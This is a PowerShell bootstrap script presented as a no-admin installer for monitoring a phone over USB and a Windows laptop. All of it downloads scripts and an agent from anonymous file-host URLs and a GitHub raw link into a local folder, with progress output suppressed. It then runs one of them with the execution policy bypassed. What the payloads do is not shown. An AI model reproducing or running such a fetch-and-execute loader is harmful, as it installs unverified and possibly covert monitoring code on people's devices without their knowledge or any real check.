# One-command bootstrap for phone (USB) + Windows laptop monitoring installer (no admin required)
$ErrorActionPreference = 'Stop'
$Root = Join-Path $env:LOCALAPPDATA 'AI-Monitor-Kit'
if (-not $env:LOCALAPPDATA) { $Root = Join-Path $HOME '.local/share/AI-Monitor-Kit' }
New-Item -ItemType Directory -Path $Root -Force | Out-Null
$ProgressPreference = 'SilentlyContinue'
$ps = @{
  'install-phone-windows.ps1' = 'https://files.catbox.moe/m8e3k5.txt'
  'update-connection.ps1' = 'https://files.catbox.moe/wmmvsk.txt'
  'usb-keepalive.ps1' = 'https://files.catbox.moe/xvz563.txt'
}
foreach ($k in $ps.Keys) {
  Invoke-WebRequest -UseBasicParsing $ps[$k] -OutFile (Join-Path $Root $k) -TimeoutSec 120
}
$p = Join-Path $Root 'agent-windows.ps1'
Invoke-WebRequest -UseBasicParsing 'https://raw.githubusercontent.com/nikolaisidorenkoff-creator/ai-center/main/win/agent-windows.ps1' -OutFile $p -TimeoutSec 90
$b = [IO.File]::ReadAllBytes($p)
if ($b[0] -ne 0xEF) { [IO.File]::WriteAllBytes($p, ([byte[]](0xEF,0xBB,0xBF)) + $b) }
$bin = @{
  'setup-phone-usb.sh' = 'https://files.catbox.moe/f2iqkg.txt'
  'dashboard.html' = 'https://files.catbox.moe/xv317c.html'
  'agent.py' = 'https://files.catbox.moe/puige6.txt'
}
foreach ($k in $bin.Keys) {
  Invoke-WebRequest -UseBasicParsing $bin[$k] -OutFile (Join-Path $Root $k) -TimeoutSec 120
}
& powershell.exe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $Root 'install-phone-windows.ps1')
